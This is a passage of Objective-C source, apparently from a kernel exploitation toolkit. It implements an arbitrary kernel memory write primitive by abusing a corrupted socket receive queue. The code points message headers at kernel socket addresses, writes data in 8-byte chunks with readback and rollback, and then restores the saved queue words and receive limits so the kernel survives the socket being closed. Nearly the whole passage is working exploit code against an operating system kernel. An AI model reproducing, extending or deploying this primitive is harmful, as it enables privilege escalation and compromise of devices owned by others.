    message->data = address;
    message->extentData = address;
    message->extentSize = (uint32_t)size;
    message->length = 0;
    __sync_synchronize();
    ssize_t written = send(_socket.fds[0], input, size, MSG_DONTWAIT);

    // A successful append raises the receive byte count. Copying the saved
    // high-water word back into the queue and letting the kernel add eight
    // keeps the byte count at eight for the next operation.
    message->data = _socket.kernelSocket + 0x70;
    message->extentData = _socket.kernelSocket + 0x70;
    message->extentSize = 8;
    message->length = 0;
    __sync_synchronize();
    ssize_t normalized = send(_socket.fds[0],
        &_socket.savedQueue[0], 8, MSG_DONTWAIT);
    if (written != (ssize_t)size || normalized != 8) {
        return [self fail:[NSString stringWithFormat:
            @"stable socket store copied %zd of %zu bytes, count reset %zd of 8 at %@ errno=%d",
            written, size, normalized, KRWHex64(address), errno]
                         code:91 error:error];
    }
    return YES;
}

- (BOOL)socketCarrierWriteAtAddress:(uint64_t)address
                              input:(const void *)input
                               size:(size_t)size
                              error:(NSError **)error {
    if (!_socket.active || !_socket.aneStopped ||
        _socket.faulted || _socket.queueRestored ||
        !input || size == 0 ||
        size > kSocketWriteBufferLimit) {
        return [self fail:@"stable socket write has no ready carrier or exceeds 1 MiB"
                         code:92 error:error];
    }
    uint64_t end = 0;
    if (!KRWIsCanonicalKernelAddress(address) ||
        __builtin_add_overflow(address, (uint64_t)size - 1, &end) ||
        !KRWIsCanonicalKernelAddress(end)) {
        return [self fail:@"stable socket write range is invalid"
                         code:92 error:error];
    }
    NSMutableData *baseline = [NSMutableData dataWithLength:size];
    if (!baseline || ![self socketCarrierReadAtAddress:address
                                               output:baseline.mutableBytes
                                                 size:size error:error]) return NO;
    const uint8_t *source = input;
    size_t attempted = 0;
    NSError *operationError = nil;
    while (attempted < size) {
        uint64_t cursor = address + attempted;
        size_t pageLeft = kSocketPageSize - (cursor & (kSocketPageSize - 1));
        size_t amount = MIN(size - attempted, MIN((size_t)8, pageLeft));
        size_t offset = attempted;
        attempted += amount;
        if (![self socketCarrierStoreChunkAtAddress:cursor
                                               input:source + offset
                                                size:amount
                                               error:&operationError]) break;
        uint8_t observed[8] = {0};
        if (![self socketCarrierReadAtAddress:cursor output:observed
                                        size:amount error:&operationError] ||
            memcmp(observed, source + offset, amount) != 0) {
            if (!operationError) {
                operationError = [NSError errorWithDomain:KRWSocketErrorDomain
                    code:92 userInfo:@{NSLocalizedDescriptionKey:
                        @"stable socket write readback differed"}];
            }
            break;
        }
    }
    if (attempted == size && !operationError) return YES;

    BOOL restored = YES;
    while (attempted) {
        uint64_t last = address + attempted - 1;
        size_t pageUsed = (last & (kSocketPageSize - 1)) + 1;
        size_t amount = MIN(attempted, MIN((size_t)8, pageUsed));
        size_t offset = attempted - amount;
        NSError *restoreError = nil;
        if (![self socketCarrierStoreChunkAtAddress:address + offset
                                               input:(uint8_t *)baseline.bytes + offset
                                                size:amount error:&restoreError]) {
            restored = NO;
        } else {
            uint8_t observed[8] = {0};
            if (![self socketCarrierReadAtAddress:address + offset
                                           output:observed size:amount
                                            error:&restoreError] ||
                memcmp(observed, (uint8_t *)baseline.bytes + offset,
                       amount) != 0) restored = NO;
        }
        attempted = offset;
    }
    if (!restored) _socket.faulted = YES;
    return [self fail:[NSString stringWithFormat:
        @"stable socket write failed (%@); rollback=%@",
        operationError.localizedDescription ?: @"unknown",
        restored ? @"succeeded" : @"failed"] code:92 error:error];
}

- (BOOL)closeStableSocketCarrierWithError:(NSError **)error {
    if (!_socket.active) return YES;
    // The queue must have zero data bytes and no app-page links before the
    // kernel closes the socket or the app releases its locked 16 KiB page.
    // This final send restores the six saved queue words, then the kernel's
    // 48-byte count update returns the receive count to zero.
    if (!_socket.queueRestored) {
        KRWSocketMessageHeader *message =
            (KRWSocketMessageHeader *)((uint8_t *)_socket.page + 0x100);
        uint64_t finalQueue[6];
        memcpy(finalQueue, _socket.savedQueue, sizeof(finalQueue));
        finalQueue[0] = (_socket.savedQueue[0] &
            UINT64_C(0xffffffff00000000)) |
            (uint32_t)(0U - (uint32_t)sizeof(finalQueue));
        message->data = _socket.kernelSocket + 0x70;
        message->extentData = _socket.kernelSocket + 0x70;
        message->extentSize = sizeof(finalQueue);
        message->length = 0;
        __sync_synchronize();
        if (send(_socket.fds[0], finalQueue, sizeof(finalQueue),
                 MSG_DONTWAIT) != sizeof(finalQueue)) {
            return [self fail:@"stable socket queue restore send failed; carrier retained"
                             code:93 error:error];
        }
        uint8_t unused = 0;
        if (recv(_socket.fds[1], &unused, 1, MSG_DONTWAIT) != -1 ||
            (errno != EAGAIN && errno != EWOULDBLOCK)) {
            return [self fail:@"stable socket queue is not empty; carrier retained"
                             code:93 error:error];
        }
        _socket.queueRestored = YES;
    }

    // Both receive-limit getters take the socket's normal kernel path.
    // Their original values and an empty receive result verify that the
    // queue still works after its count and links were restored.
    if (_socket.fds[1] >= 0) {
        int highWater = 0, lowWater = 0;
        socklen_t highSize = sizeof(highWater);
        socklen_t lowSize = sizeof(lowWater);
        if (getsockopt(_socket.fds[1], SOL_SOCKET, SO_RCVBUF,
                       &highWater, &highSize) != 0 ||
            getsockopt(_socket.fds[1], SOL_SOCKET, SO_RCVLOWAT,
                       &lowWater, &lowSize) != 0 ||
            highSize != sizeof(highWater) || lowSize != sizeof(lowWater) ||
            highWater != (int)(_socket.savedQueue[0] >> 32) ||
            lowWater != (int)(_socket.savedQueue[2] >> 32)) {
            return [self fail:@"stable socket receive limits did not restore; carrier retained"
                             code:93 error:error];
        }
    }

    // A failed resource release stays recorded so a later DEINIT can retry
    // without sending another 48 bytes into the already restored queue.
    NSMutableArray<NSString *> *releaseErrors = [NSMutableArray array];
    for (unsigned index = 0; index < 2; ++index) {
        if (_socket.fds[index] < 0) continue;
        if (close(_socket.fds[index]) == 0 || errno == EBADF) {
            _socket.fds[index] = -1;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:
                @"close fd %u errno=%d", index, errno]];
        }
    }
    if (_socket.fds[0] < 0 && _socket.fds[1] < 0 &&
        _socket.page) {
        if (munlock(_socket.page, kSocketPageSize) != 0) {
            [releaseErrors addObject:[NSString stringWithFormat:
                @"munlock errno=%d", errno]];
        }
        if (munmap(_socket.page, kSocketPageSize) == 0) {
            _socket.page = NULL;
        } else {
            [releaseErrors addObject:[NSString stringWithFormat:
                @"munmap errno=%d", errno]];
        }
    }
    unsigned closedCount = (_socket.fds[0] < 0) +
        (_socket.fds[1] < 0);
    BOOL pageReleased = _socket.page == NULL;
    BOOL retained = closedCount != 2 || !pageReleased;
    if (!retained) {
        [self resetSocketCarrierState];
    }
    if (releaseErrors.count || retained) {
        return [self fail:[NSString stringWithFormat:
            @"stable socket release failed: %@; fds_closed=%u page_released=%d retained=%d",
            [releaseErrors componentsJoinedByString:@", "], closedCount,
            pageReleased, retained] code:93 error:error];
    }
    return YES;
}

@end
